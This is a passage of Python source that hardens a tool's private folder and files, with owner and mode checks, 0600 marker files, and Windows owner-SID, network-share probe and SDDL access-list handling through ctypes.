def _is_own_marker(*, folder: _TreeFolder, name: str, shown_from: Path, owners: _Owners) -> bool:
    """Whether the entry ``name`` in ``folder`` holds the user's own marker.

    That is a regular file with one name, which the user owns
    (`_Owners.is_users`), and which holds a marker's JSON body
    (`_holds_marker_body`); on POSIX it also
    has no group or other mode bits. Another account can neither change the
    mode of the user's file nor write into a 0600 one, so a file it planted at
    the name, a second name of one of the user's files, and a file of the
    user's it renamed to the name are no marker. The owner and the mode are
    not compared where the filesystem records no owner or keeps no modes. On
    Windows a marker whose owner Windows denies the user reading raises
    `_OwnerUnreadable`, naming it as possibly another account's. Any other
    error reading it is no marker, so the walk runs again.
    """
    try:
        return _holds_own_marker(folder=folder, name=name, shown_from=shown_from, owners=owners)
    except PrivateFolderRefused:
        raise
    except OSError:
        return False


def _holds_own_marker(
    *, folder: _TreeFolder, name: str, shown_from: Path, owners: _Owners, remove: bool = False
) -> bool:
    """`_is_own_marker`'s test, raising the OSError of a read that fails, FileNotFoundError among them.

    `_drop_markers` needs the error: a marker it couldn't read may still
    count at the next visit.
    """
    st = folder.lstat(name)
    if not stat.S_ISREG(st.st_mode) or st.st_nlink < 1:
        return False
    if st.st_nlink > 1 and not remove:
        return False
    shown = os.path.relpath(folder.path / name, shown_from)
    # The user's own only: a marker root made in ~/.anton is no marker either.
    if not owners.is_users(path=folder.entry(name), st=st, shown=shown, follow=False):
        return False
    shared_bits = stat.S_IMODE(st.st_mode) & (stat.S_IRWXG | stat.S_IRWXO)
    if st.st_nlink == 1 and not _IS_WINDOWS and shared_bits and owners.recorded() and owners.modes_kept():
        return False
    return _holds_marker_body(folder=folder, name=name, st=st)


def _holds_marker_body(*, folder: _TreeFolder, name: str, st: os.stat_result) -> bool:
    """Whether the file ``st`` describes, at ``name`` in ``folder``, holds a marker's body (`_MarkerBody`).

    False when another file has taken its name since the lstat. An error
    reading the file is raised (`_holds_own_marker`).
    """
    fd = folder.open(name, os.O_RDONLY | _O_NOFOLLOW | _O_NONBLOCK | _O_CLOEXEC | _O_BINARY)
    with os.fdopen(fd, "rb") as handle:
        if not os.path.samestat(os.fstat(handle.fileno()), st):
            return False
        raw = handle.read(_MARKER_MAX_BYTES + 1)
    if len(raw) > _MARKER_MAX_BYTES:
        return False
    try:
        _MarkerBody.model_validate_json(raw)
    except ValidationError:
        return False
    return True


def _write_marker(*, folder: _TreeFolder, marker: str, shown_from: Path, owners: _Owners) -> None:
    """Leave the marker, 0600, in ``folder`` at the first of its names (`_marker_names`) that is free.

    A name that already holds the user's marker counts as written. When
    another entry holds every name, or the marker can't be written, as on a
    read-only filesystem, the walk passed but runs again next time. A write
    that fails once the file exists, as on a full disk, removes that file, so
    the next walk writes the first name again.
    """
    instant = datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")
    body = (_MarkerBody(tightenedAt=instant).model_dump_json(by_alias=True) + "\n").encode("ascii")
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | _O_NOFOLLOW | _O_CLOEXEC | _O_BINARY
    for name in _marker_names(marker):
        try:
            fd = folder.open(name, flags, PRIVATE_FILE_MODE)
        except FileExistsError:
            if _is_own_marker(folder=folder, name=name, shown_from=shown_from, owners=owners):
                return
            continue
        except OSError as exc:
            _warn_marker_not_written(cause=exc)
            return
        try:
            with os.fdopen(fd, "wb") as handle:
                handle.write(body)
        except OSError as exc:
            # An empty file left at the name would send every later marker to the second one.
            try:
                folder.unlink(name)
            except OSError:
                pass
            _warn_marker_not_written(cause=exc)
        return
    _log.warning(
        "Another entry holds every marker name",
        extra={"event": "private_tree_marker_taken"},
    )


def _warn_marker_not_written(*, cause: OSError) -> None:
    _log.warning(
        "Could not record that a folder's entries were checked; the check runs again next time",
        extra={"event": "private_tree_marker_not_written", "reason": errno.errorcode.get(cause.errno or 0, "unknown")},
    )


def tighten_private_file(*, path: Path) -> None:
    """Make an existing file at ``path`` readable and writable only by its owner (0600).

    Does nothing when nothing holds the name, and nothing on Windows, where
    the folder's access list decides who can read the file. A symbolic link,
    anything but a regular file, a file another account owns, and a file
    whose other names only the user can have made (`is_own_hard_link`), such
    as a ``.env`` hard-linked from the user's dotfiles, are left as they are.
    So is a file on a filesystem that keeps no modes, after a warning
    (`give_private_file_mode`); any other chmod error raises
    PrivateFolderRefused, naming the file.
    """
    if _IS_WINDOWS:
        return
    try:
        st = os.lstat(path)
    except FileNotFoundError:
        return
    if not stat.S_ISREG(st.st_mode):
        _log.info(
            "Left a file's permissions as they are",
            extra={"event": "private_file_left", "reason": "not_a_regular_file"},
        )
        return
    if st.st_uid != os.getuid():
        _log.info(
            "Left a file's permissions as they are",
            extra={"event": "private_file_left", "reason": "other_owner"},
        )
        return
    if is_own_hard_link(st):
        _log.info(
            "Left a file's permissions as they are",
            extra={"event": "private_file_left", "reason": "own_hard_link"},
        )
        return
    if stat.S_IMODE(st.st_mode) == PRIVATE_FILE_MODE:
        return
    fd = os.open(path, os.O_RDONLY | _O_NOFOLLOW | _O_NONBLOCK | _O_CLOEXEC)
    try:
        # The same file the lstat saw, not one swapped in after it.
        if os.path.samestat(os.fstat(fd), st):
            give_private_file_mode(fd=fd, path=path)
    finally:
        os.close(fd)


def keeps_profile_list(*, path: Path) -> bool:
    """Whether ``path`` is a Windows folder in the user's profile, once resolved.

    Such a folder, as ``~/.anton`` usually is, keeps the profile's list, which
    already shuts out other standard accounts (`anton_home`), so anton gives
    it no owner-only list and never walks it (`check_private_tree_once`).
    """
    return _IS_WINDOWS and _is_within(path=path, root=Path.home())


def _is_within(*, path: Path, root: Path) -> bool:
    """Whether ``path`` sits in ``root`` once both are resolved, ignoring case on Windows."""
    resolved = os.path.normcase(os.path.realpath(path))
    base = os.path.normcase(os.path.realpath(root))
    try:
        return os.path.commonpath([resolved, base]) == base
    except ValueError:
        # Different drives.
        return False


# ── Windows ──────────────────────────────────────────────────────────────────

_READ_CONTROL = 0x00020000
_WRITE_DAC = 0x00040000
_DACL_SECURITY_INFORMATION = 0x4
_PROTECTED_DACL_SECURITY_INFORMATION = 0x80000000
_ERROR_NOT_ALL_ASSIGNED = 1300
_FILE_ATTRIBUTE_TAG_INFO = 9
_DELETE = 0x00010000
_FILE_READ_ATTRIBUTES = 0x0080
_FILE_SHARE_ALL = 0x1 | 0x2 | 0x4
_CREATE_NEW = 1
_OPEN_EXISTING = 3
_FILE_FLAG_BACKUP_SEMANTICS = 0x02000000
_FILE_FLAG_OPEN_REPARSE_POINT = 0x00200000
_FILE_FLAG_DELETE_ON_CLOSE = 0x04000000
_SE_FILE_OBJECT = 1
_OWNER_SECURITY_INFORMATION = 0x1
_TOKEN_QUERY = 0x0008
_TOKEN_USER = 1


class _Win32(NamedTuple):
    """ctypes with kernel32 and advapi32 loaded and declared for the calls below.

    ``file_information`` is the BY_HANDLE_FILE_INFORMATION structure that
    GetFileInformationByHandle fills, ``file_id_information`` the
    FILE_ID_INFO one that GetFileInformationByHandleEx fills,
    ``file_rename_information`` the head of the FILE_RENAME_INFO one that
    SetFileInformationByHandle reads, and ``file_basic_information`` the
    FILE_BASIC_INFO one it reads to set a file's attributes.
    """

    ctypes: Any
    kernel32: Any
    advapi32: Any
    file_information: Any
    file_id_information: Any
    file_rename_information: Any
    file_basic_information: Any


@functools.lru_cache(maxsize=1)
def _win32() -> _Win32:
    """kernel32 and advapi32 with the signatures used below, through new loaders
    so no other module's ctypes declarations change. Built once: the one-time
    walk reads an owner for every entry."""
    import ctypes
    from ctypes import wintypes

    class _FileInformation(ctypes.Structure):
        _fields_ = [
            ("dwFileAttributes", wintypes.DWORD),
            ("ftCreationTime", wintypes.FILETIME),
            ("ftLastAccessTime", wintypes.FILETIME),
            ("ftLastWriteTime", wintypes.FILETIME),
            ("dwVolumeSerialNumber", wintypes.DWORD),
            ("nFileSizeHigh", wintypes.DWORD),
            ("nFileSizeLow", wintypes.DWORD),
            ("nNumberOfLinks", wintypes.DWORD),
            ("nFileIndexHigh", wintypes.DWORD),
            ("nFileIndexLow", wintypes.DWORD),
        ]

    class _FileIdInformation(ctypes.Structure):
        _fields_ = [("VolumeSerialNumber", ctypes.c_ulonglong), ("FileId", ctypes.c_ubyte * 16)]

    class _FileRenameInformation(ctypes.Structure):
        # FileRenameInfoEx reads the first field as its flags; the name runs
        # on past the one character declared here.
        _fields_ = [
            ("Flags", wintypes.DWORD),
            ("RootDirectory", wintypes.HANDLE),
            ("FileNameLength", wintypes.DWORD),
            ("FileName", wintypes.WCHAR * 1),
        ]

    class _FileBasicInformation(ctypes.Structure):
        _fields_ = [
            ("CreationTime", ctypes.c_int64),
            ("LastAccessTime", ctypes.c_int64),
            ("LastWriteTime", ctypes.c_int64),
            ("ChangeTime", ctypes.c_int64),
            ("FileAttributes", wintypes.DWORD),
        ]

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
    kernel32.GetFileInformationByHandle.argtypes = [wintypes.HANDLE, ctypes.POINTER(_FileInformation)]
    kernel32.GetFileInformationByHandle.restype = wintypes.BOOL
    kernel32.GetFileInformationByHandleEx.argtypes = [wintypes.HANDLE, ctypes.c_int, ctypes.c_void_p, wintypes.DWORD]
    kernel32.GetFileInformationByHandleEx.restype = wintypes.BOOL
    kernel32.SetFileInformationByHandle.argtypes = [wintypes.HANDLE, ctypes.c_int, ctypes.c_void_p, wintypes.DWORD]
    kernel32.SetFileInformationByHandle.restype = wintypes.BOOL
    kernel32.GetFileAttributesW.argtypes = [wintypes.LPCWSTR]
    kernel32.GetFileAttributesW.restype = wintypes.DWORD
    kernel32.SetFileAttributesW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD]
    kernel32.SetFileAttributesW.restype = wintypes.BOOL
    kernel32.CreateFileW.argtypes = [
        wintypes.LPCWSTR,
        wintypes.DWORD,
        wintypes.DWORD,
        ctypes.c_void_p,
        wintypes.DWORD,
        wintypes.DWORD,
        wintypes.HANDLE,
    ]
    kernel32.CreateFileW.restype = wintypes.HANDLE
    kernel32.GetFinalPathNameByHandleW.argtypes = [wintypes.HANDLE, wintypes.LPWSTR, wintypes.DWORD, wintypes.DWORD]
    kernel32.GetFinalPathNameByHandleW.restype = wintypes.DWORD
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.CloseHandle.restype = wintypes.BOOL
    kernel32.LocalFree.argtypes = [ctypes.c_void_p]
    kernel32.LocalFree.restype = ctypes.c_void_p
    kernel32.GetCurrentProcess.restype = wintypes.HANDLE
    kernel32.GetSystemDirectoryW.argtypes = [wintypes.LPWSTR, wintypes.UINT]
    kernel32.GetSystemDirectoryW.restype = wintypes.UINT
    advapi32.GetSecurityInfo.argtypes = [
        wintypes.HANDLE,
        ctypes.c_int,
        wintypes.DWORD,
        ctypes.POINTER(ctypes.c_void_p),
        ctypes.POINTER(ctypes.c_void_p),
        ctypes.POINTER(ctypes.c_void_p),
        ctypes.POINTER(ctypes.c_void_p),
        ctypes.POINTER(ctypes.c_void_p),
    ]
    advapi32.GetSecurityInfo.restype = wintypes.DWORD
    advapi32.ConvertStringSecurityDescriptorToSecurityDescriptorW.argtypes = [
        wintypes.LPCWSTR, wintypes.DWORD, ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(wintypes.DWORD)
    ]
    advapi32.ConvertStringSecurityDescriptorToSecurityDescriptorW.restype = wintypes.BOOL
    advapi32.GetSecurityDescriptorDacl.argtypes = [
        ctypes.c_void_p, ctypes.POINTER(wintypes.BOOL), ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(wintypes.BOOL)
    ]
    advapi32.GetSecurityDescriptorDacl.restype = wintypes.BOOL
    advapi32.SetSecurityInfo.argtypes = [
        wintypes.HANDLE, ctypes.c_int, wintypes.DWORD, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p
    ]
    advapi32.SetSecurityInfo.restype = wintypes.DWORD
    advapi32.ConvertSidToStringSidW.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p)]
    advapi32.ConvertSidToStringSidW.restype = wintypes.BOOL
    advapi32.OpenProcessToken.argtypes = [wintypes.HANDLE, wintypes.DWORD, ctypes.POINTER(wintypes.HANDLE)]
    advapi32.OpenProcessToken.restype = wintypes.BOOL
    advapi32.GetTokenInformation.argtypes = [
        wintypes.HANDLE,
        ctypes.c_int,
        ctypes.c_void_p,
        wintypes.DWORD,
        ctypes.POINTER(wintypes.DWORD),
    ]
    advapi32.GetTokenInformation.restype = wintypes.BOOL
    kernel32.GetComputerNameW.argtypes = [wintypes.LPWSTR, ctypes.POINTER(wintypes.DWORD)]
    kernel32.GetComputerNameW.restype = wintypes.BOOL
    advapi32.LookupAccountNameW.argtypes = [
        wintypes.LPCWSTR,
        wintypes.LPCWSTR,
        ctypes.c_void_p,
        ctypes.POINTER(wintypes.DWORD),
        wintypes.LPWSTR,
        ctypes.POINTER(wintypes.DWORD),
        ctypes.POINTER(wintypes.DWORD),
    ]
    advapi32.LookupAccountNameW.restype = wintypes.BOOL
    return _Win32(
        ctypes=ctypes,
        kernel32=kernel32,
        advapi32=advapi32,
        file_information=_FileInformation,
        file_id_information=_FileIdInformation,
        file_rename_information=_FileRenameInformation,
        file_basic_information=_FileBasicInformation,
    )


def _sid_text(*, win: _Win32, sid: int) -> str:
    """A SID as text, such as ``S-1-5-18``."""
    text = win.ctypes.c_void_p()
    if not win.advapi32.ConvertSidToStringSidW(sid, win.ctypes.byref(text)):
        raise win.ctypes.WinError(win.ctypes.get_last_error())
    try:
        return win.ctypes.wstring_at(text.value)
    finally:
        win.kernel32.LocalFree(text)


def _windows_owner_sid(*, path: Path, follow: bool) -> str:
    """The SID that owns ``path``, read through a handle.

    Without ``follow`` the handle is the link or junction itself
    (FILE_FLAG_OPEN_REPARSE_POINT), so no reparse point can redirect the read.
    Raises OSError, FileNotFoundError among them, when Windows can't say.
    """
    win = _win32()
    ctypes = win.ctypes
    flags = _FILE_FLAG_BACKUP_SEMANTICS | (0 if follow else _FILE_FLAG_OPEN_REPARSE_POINT)
    handle = win.kernel32.CreateFileW(str(path), _READ_CONTROL, _FILE_SHARE_ALL, None, _OPEN_EXISTING, flags, None)
    if handle in (None, ctypes.c_void_p(-1).value):
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        return _handle_owner_sid(win=win, handle=handle, path=path)
    finally:
        win.kernel32.CloseHandle(handle)


def _opened_owner_sid(*, fd: int, path: Path) -> str:
    """The SID that owns the file open at the descriptor ``fd``, which ``path`` names, read through that open (`_handle_owner_sid`).

    ``os.open`` asks for read access, which includes the right to read the
    file's owner.
    """
    import msvcrt

    return _handle_owner_sid(win=_win32(), handle=msvcrt.get_osfhandle(fd), path=path)


def _windows_probe_owner_sid(*, folder: Path, st: os.stat_result) -> str | None:
    """The SID Windows makes the owner of a new file this process creates in ``folder``, whose lstat is ``st``.

    The folder is held open first, without following a link, and must still
    be the folder ``st`` describes (`_require_handle_is_folder`). None, with
    no file made, when that folder is on a local volume (`_is_remote_nt_path`):
    there the folder's owner controls the list the file would inherit, so it
    could take the file over before its owner is read. On a network volume
    the file is created only where nothing holds its name (CREATE_NEW), so no
    entry at the name, a reparse point included, is followed, and the folder
    Windows names as the file's parent must be the one held open: a link
    another account swapped in at the folder's name, and back, would put the
    file on that account's share, which then answers for the folder, and a
    share can report any volume serial. The file's owner is read through its
    handle, and Windows deletes the file when the handle closes. Raises
    OSError when the folder changed, when the file can't be made, and when it
    landed in another folder.
    """
    win = _win32()
    ctypes = win.ctypes
    invalid = (None, ctypes.c_void_p(-1).value)
    held = win.kernel32.CreateFileW(
        str(_long_path(folder)),
        _FILE_READ_ATTRIBUTES,
        _FILE_SHARE_ALL,
        None,
        _OPEN_EXISTING,
        _FILE_FLAG_BACKUP_SEMANTICS | _FILE_FLAG_OPEN_REPARSE_POINT,
        None,
    )
    if held in invalid:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        _require_handle_is_folder(win=win, handle=held, folder=folder, st=st)
        held_path = _handle_final_path(win=win, handle=held)
        if not _is_remote_nt_path(held_path):
            return None
        probe = _long_path(folder / f".anton-owner-probe-{secrets.token_hex(8)}")
        flags = _FILE_FLAG_DELETE_ON_CLOSE | _FILE_FLAG_OPEN_REPARSE_POINT
        handle = win.kernel32.CreateFileW(str(probe), _READ_CONTROL | _DELETE, 0, None, _CREATE_NEW, flags, None)
        if handle in invalid:
            raise ctypes.WinError(ctypes.get_last_error())
        try:
            parent = os.path.dirname(_handle_final_path(win=win, handle=handle))
            if os.path.normcase(parent) != os.path.normcase(held_path):
                raise OSError(errno.EXDEV, "The file anton made is not in the folder anton checked", str(probe))
            return _handle_owner_sid(win=win, handle=handle, path=probe)
        finally:
            win.kernel32.CloseHandle(handle)
    finally:
        win.kernel32.CloseHandle(held)


#: The NT device every network volume's path starts with, a mapped drive's
#: included, as GetFinalPathNameByHandleW names it with VOLUME_NAME_NT.
_NETWORK_DEVICE = "\\device\\mup\\"


def _is_remote_nt_path(nt_path: str) -> bool:
    """Whether a path as `_handle_final_path` gives it is on a network volume, such as an SMB share."""
    return nt_path.lower().startswith(_NETWORK_DEVICE)


#: GetFileInformationByHandleEx's class for FILE_ID_INFO.
_FILE_ID_INFO = 18
#: The attribute bits Windows reports for a folder and for a link or junction.
_FILE_ATTRIBUTE_DIRECTORY = 0x10
_FILE_ATTRIBUTE_REPARSE_POINT = 0x400


def _require_handle_is_folder(
    *, win: _Win32, handle: int, folder: Path, st: os.stat_result, allow_cloud: bool = False
) -> None:
    """Raise OSError unless the entry open at ``handle`` is the folder ``st`` describes, and no link or junction.

    Python's ``st_dev`` is the volume's 64-bit serial where Windows reports
    one (FILE_ID_INFO), and its 32-bit serial otherwise, which is the low 32
    bits of the 64-bit one. Its ``st_ino`` is FILE_ID_INFO's 128-bit file ID
    where Python 3.12 reads one, and the 64-bit file index otherwise. A share
    can answer the two calls differently, so either answer counts.
    """
    ctypes = win.ctypes
    information = win.file_information()
    if not win.kernel32.GetFileInformationByHandle(handle, ctypes.byref(information)):
        raise ctypes.WinError(ctypes.get_last_error())
    serials = {information.dwVolumeSerialNumber}
    file_ids = {(information.nFileIndexHigh << 32) | information.nFileIndexLow}
    id_information = win.file_id_information()
    if win.kernel32.GetFileInformationByHandleEx(
        handle, _FILE_ID_INFO, ctypes.byref(id_information), ctypes.sizeof(id_information)
    ):
        serials.add(id_information.VolumeSerialNumber)
        file_ids.add(int.from_bytes(bytes(id_information.FileId), "little"))
    if st.st_dev not in serials and st.st_dev & 0xFFFFFFFF not in serials:
        raise OSError(errno.EXDEV, "The folder is on another volume than the one anton checked", str(folder))
    attributes = information.dwFileAttributes
    is_folder = bool(attributes & _FILE_ATTRIBUTE_DIRECTORY)
    if attributes & _FILE_ATTRIBUTE_REPARSE_POINT:
        # The owner probe excludes all reparse points. The ACL setter can
        # also protect a cloud directory if its tag does not redirect names.
        tag = (ctypes.c_uint32 * 2)()
        is_folder = (
            is_folder and allow_cloud
            and win.kernel32.GetFileInformationByHandleEx(handle, _FILE_ATTRIBUTE_TAG_INFO, tag, ctypes.sizeof(tag))
            and bool(tag[1]) and not tag[1] & _REPARSE_TAG_NAME_SURROGATE
        )
    if not is_folder or st.st_ino not in file_ids:
        raise OSError(errno.EXDEV, "The folder changed while anton checked it", str(folder))


#: GetFinalPathNameByHandleW's flags for the name a file was opened by, past
#: every link, under its volume's device name, such as \Device\HarddiskVolume3,
#: or \Device\Mup for a share.
_FILE_NAME_OPENED = 0x8
_VOLUME_NAME_NT = 0x2


def _handle_final_path(*, win: _Win32, handle: int) -> str:
    """The path of the file open at ``handle``, as Windows names it on its volume's device."""
    ctypes = win.ctypes
    size = 1024
    while True:
        buffer = ctypes.create_unicode_buffer(size)
        length = win.kernel32.GetFinalPathNameByHandleW(handle, buffer, size, _FILE_NAME_OPENED | _VOLUME_NAME_NT)
        if not length:
            raise ctypes.WinError(ctypes.get_last_error())
        if length < size:
            return buffer.value
        # Too small: the length asked for counts the closing NUL.
        size = length


def _handle_owner_sid(*, win: _Win32, handle: int, path: Path) -> str:
    """The owner's SID of the file or folder open at ``handle``, which ``path`` names."""
    ctypes = win.ctypes
    owner = ctypes.c_void_p()
    descriptor = ctypes.c_void_p()
    status = win.advapi32.GetSecurityInfo(
        handle,
        _SE_FILE_OBJECT,
        _OWNER_SECURITY_INFORMATION,
        ctypes.byref(owner),
        None,
        None,
        None,
        ctypes.byref(descriptor),
    )
    if status:
        raise ctypes.WinError(status)
    try:
        if not owner.value:
            raise OSError(errno.EACCES, "Windows reported no owner", str(path))
        return _sid_text(win=win, sid=owner.value)
    finally:
        win.kernel32.LocalFree(descriptor)


def _windows_keeps_no_owner(*, folder: Path, st: os.stat_result) -> bool:
    """Whether the Windows volume holding ``folder``, whose lstat is ``st``, records no owner, as `_keeps_no_owner` asks on POSIX.

    A non-domain SMB or NAS share can report every owner as one of the
    server's own SIDs, such as Samba's ``S-1-22-1-<uid>``, never the user's.
    The test is a file this process makes in the folder
    (`_windows_probe_owner_sid`): when Windows reports an owner for it that
    `_owner_is_accepted` refuses too, the volume doesn't record the creator.
    False when that owner is accepted, so a foreign owner in the folder is
    real, and False when the folder is no longer the one ``st`` describes or
    the file can't be made in it.

    Always False on a local volume, where no file is made. The new file would
    inherit the folder's list, which the folder's owner controls, so that
    owner could open the file and make itself its owner before anton read
    it. A local folder another account owns is therefore refused. A FAT or
    exFAT drive, which records no owner at all, never gets here: it keeps no
    access lists (`_volume_keeps_acls`), which every caller asks first.
    """
    try:
        probe_sid = _windows_probe_owner_sid(folder=folder, st=st)
    except (AttributeError, OSError):
        return False
    if probe_sid is None:
        return False
    user_sid = _current_user_sid()
    return bool(user_sid) and not _owner_is_accepted(owner_sid=probe_sid, user_sid=user_sid)


@functools.lru_cache(maxsize=1)
def _current_user_sid() -> str | None:
    """The SID of the account this process runs as, from its token, or None when Windows can't say.

    The owner-only list names it, and a folder it owns counts as the user's.
    It comes from the process token rather than from ``whoami``, whose output
    a program at that name earlier on the search path could choose.
    """
    try:
        win = _win32()
        ctypes = win.ctypes
        from ctypes import wintypes

        token = wintypes.HANDLE()
        if not win.advapi32.OpenProcessToken(win.kernel32.GetCurrentProcess(), _TOKEN_QUERY, ctypes.byref(token)):
            return None
        try:
            needed = wintypes.DWORD()
            win.advapi32.GetTokenInformation(token, _TOKEN_USER, None, 0, ctypes.byref(needed))
            if not needed.value:
                return None
            buffer = ctypes.create_string_buffer(needed.value)
            if not win.advapi32.GetTokenInformation(token, _TOKEN_USER, buffer, needed, ctypes.byref(needed)):
                return None
            # TOKEN_USER begins with SID_AND_ATTRIBUTES, whose first field is the SID.
            sid = ctypes.cast(buffer, ctypes.POINTER(ctypes.c_void_p))[0]
            return _sid_text(win=win, sid=sid)
        finally:
            win.kernel32.CloseHandle(token)
    except (AttributeError, OSError):
        return None


def _require_user_sid(*, path: Path) -> str:
    """The current user's SID, or PrivateFolderRefused: without it no owner can be checked."""
    user_sid = _current_user_sid()
    if not user_sid:
        raise PrivateFolderRefused(
            errno.EACCES, f"Could not read the current Windows account, so anton won't use {path}. Try again", str(path)
        )
    return user_sid


def _read_windows_owner(*, path: Path, shown: object, follow: bool) -> str:
    """The SID that owns ``path`` (`_windows_owner_sid`), or `_OwnerUnreadable` naming ``shown``.

    Windows denies reading the owner of a folder another account locked down,
    such as one a junction leads into, and its bare "Access is denied" names
    neither the folder nor the case.
    """
    try:
        return _windows_owner_sid(path=path, follow=follow)
    except OSError as exc:
        raise _OwnerUnreadable(path=path, shown=shown) from exc


#: Windows' ERROR_ACCESS_DENIED.
_ERROR_ACCESS_DENIED = 5


def _is_access_denied(exc: OSError) -> bool:
    """Whether Windows denied the read (ERROR_ACCESS_DENIED), rather than failing for another reason.

    Only an account that isn't an entry's owner can be kept from reading who
    owns it. An error with no Windows code, such as an owner Windows reported
    as missing, counts by its errno.
    """
    code = getattr(exc, "winerror", None)
    return code == _ERROR_ACCESS_DENIED if code is not None else exc.errno == errno.EACCES


def _owner_is_accepted(*, owner_sid: str, user_sid: str) -> bool:
    """Whether a folder with this owner can be the user's private folder."""
    return owner_sid == user_sid or owner_sid in _TRUSTED_OWNER_SIDS


def _require_windows_owner(*, path: Path, shown: object, st: os.stat_result) -> bool:
    """Refuse ``path``, whose lstat is ``st``, unless the user, Administrators or SYSTEM owns it, or its volume records no owner.

    Returns True when the owner is one of those. Returns False where the
    volume records no owner: one with no access lists, or a network volume
    where a file anton makes reports an owner outside that set too
    (`_windows_keeps_no_owner`), such as a Samba share. Such a folder is used
    as it is, with a warning, for the reason `make_private_dir` gives. A
    folder on a local volume that another account owns is always refused.
    """
    user_sid = _require_user_sid(path=path)
    if not _volume_keeps_acls(path=path):
        return False
    owner_sid = _read_windows_owner(path=path, shown=shown, follow=False)
    if _owner_is_accepted(owner_sid=owner_sid, user_sid=user_sid):
        return True
    if _windows_keeps_no_owner(folder=path, st=st):
        _warn_modes_not_kept(path=path, cause="owner_not_kept")
        return False
    raise _OwnedByAnotherAccount(path=path, shown=shown, uid=None)


def _protect_windows_dir(*, path: Path, st: os.stat_result, marker: WalkMarker | None) -> _Pinned:
    """Check the folder's owner, give it the owner-only list, and confirm it is still the folder ``st`` describes.

    A volume with no access lists, such as a FAT or exFAT drive, or one that
    records no owner (`_windows_keeps_no_owner`), is used as it is, with a
    warning, for the reason `make_private_dir` gives for modes. A folder
    whose list already is owner-only is left alone: applying it again makes
    Windows rewrite every entry below, scratchpad venvs included, at each
    command start. A restored inheritance shows in the list and gets the
    full apply. Not private when the name now holds a link or another
    folder: another account could swap in a junction while the list was
    still the inherited one, or before the file that found the volume
    records no owner was made, so that file answered for that account's
    folder. Closed when the list was applied.

    The user's own ``marker`` is removed just before the list is applied
    (`drop_tree_markers`). The folder was open until then, so the marker no
    longer says what it holds. A refusal after the list, such as from the
    check that follows it that the folder is still the one anton checked,
    then leaves no marker for the next start, which finds the list in place,
    to take: that start walks the folder. A marker that can't be read or
    removed refuses the folder before the list is applied.
    """
    if not _volume_keeps_acls(path=path):
        _warn_modes_not_kept(path=path, cause="volume_keeps_no_acls")
        return _UNCHANGED
    applied = False
    if _require_windows_owner(path=path, shown=path, st=st):
        user_sid = _require_user_sid(path=path)
        if not _acl_is_owner_only(path=path, user_sid=user_sid):
            if marker is not None:
                drop_tree_markers(folder=marker.folder, shown_from=marker.shown_from, marker=marker.name)
            _apply_owner_only_acl(path=path, user_sid=user_sid, st=st)
            applied = True
    after = os.lstat(path)
    if not os.path.samestat(after, st) or _is_name_surrogate(after) or stat.S_ISLNK(after.st_mode):
        return _NOT_PRIVATE
    return _Pinned(private=True, closed=applied)


@functools.lru_cache(maxsize=1)
def _system32() -> str:
    """Windows' System32 folder, as GetSystemDirectoryW reports it.

    Not built from ``SystemRoot``: the environment is the caller's to set.
    """
    win = _win32()
    buffer = win.ctypes.create_unicode_buffer(260)
    length = win.kernel32.GetSystemDirectoryW(buffer, len(buffer))
    if not 0 < length < len(buffer):
        raise win.ctypes.WinError(win.ctypes.get_last_error())
    return buffer.value


def _long_path(path: Path) -> Path:
    """``path`` as a real Windows opens it past 260 characters, or ``path`` itself elsewhere.

    The tests that run anton's Windows rules on another system keep that
    system's paths, so this asks the real platform, not `_IS_WINDOWS`.
    """
    if os.name != "nt":
        return path
    return Path(_extended_windows_path(os.path.abspath(path)))


def _extended_windows_path(path: str) -> str:
    """An absolute Windows path with the ``\\\\?\\`` prefix, which lifts the 260-character limit.

    A share's ``\\\\server\\share`` becomes ``\\\\?\\UNC\\server\\share``; a path that
    has the prefix already stays as it is.
    """
    if path.startswith("\\\\?\\"):
        return path
    if path.startswith("\\\\"):
        return "\\\\?\\UNC\\" + path[2:]
    return "\\\\?\\" + path


def _system_tool(name: str) -> str:
    """A System32 tool by its full path: a bare name would let Windows search
    the current folder first, which can be a repository someone else filled."""
    return ntpath.join(_system32(), name)


def _run_system_tool(argv: list[str]) -> subprocess.CompletedProcess:
    """Run a System32 tool with no window and no shell, capturing its output."""
    return subprocess.run(
        argv,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL,
        check=False,
        timeout=60,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
    )


#: The flags a folder's list may carry in SDDL before its first entry, such
#: as ``P`` for one protected from its parent's. cowork's ``readSddlList``
#: reads the same ones.
_SDDL_DACL_FLAGS = re.compile(r"(?:NO_ACCESS_CONTROL|AI|AR|P)*")
#: One ACE in SDDL: type, flags, rights, object, inherited object, SID. An
#: entry with a condition carries a seventh field in parentheses of its
#: own, so it never matches.
_SDDL_ACE = re.compile(r"\(([A-Z]+);([A-Z]*);([A-Za-z0-9]+);[^;()]*;[^;()]*;([A-Za-z0-9-]+)\)")
#: The kinds of entry that only take rights away: deny, object deny and
#: callback deny. Every other kind in a folder's list allows something.
#: cowork-server's ``_SDDL_DENY_KINDS`` is the same set. A callback entry is
#: one with a condition, which `_read_sddl` doesn't read, so a callback deny
#: never reaches a check of this set here.
_SDDL_DENY_KINDS = frozenset({"D", "OD", "XD"})
#: The kinds of entry that carry a condition: callback allow, deny and audit,
#: and their object forms. `_read_sddl` reads none of them, whether or not
#: the condition is written out, so the check fails on each and the apply
#: drops each, whether it allows or denies.
_SDDL_CALLBACK_KINDS = frozenset({"XA", "XD", "XU", "ZA", "ZD", "ZU"})


class _SddlEntry(NamedTuple):
    """One entry of a folder's list as SDDL writes it, such as ``(A;OICI;FA;;;SY)`` (`_read_sddl`)."""

    #: The entry as written.
    text: str
    #: Its kind, such as ``A`` (allow) or ``D`` (deny).
    kind: str
    #: Its flags, such as ``OI``, ``CI``, ``IO`` or ``ID`` (inherited).
